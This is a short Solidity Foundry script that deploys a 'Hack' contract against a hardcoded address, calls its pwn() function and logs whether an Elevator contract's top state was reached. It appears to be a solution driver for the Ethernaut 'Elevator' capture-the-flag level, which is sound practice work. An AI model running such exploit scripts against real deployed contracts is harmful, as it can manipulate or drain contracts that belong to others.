//SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";
import {IElevator, Hack} from "../src/ElevatorHack.sol";

contract DeployElevatorHack is Script {
    Hack public hack;
    address private target = 0xCeFa1946C6d34cD959a3975172aA4076AAa18AD1;

    function run() external {
        vm.startBroadcast();
        hack = new Hack(target);
        hack.pwn();
        vm.stopBroadcast();

        console.log("is top reached: ", IElevator(target).top());
    }
}
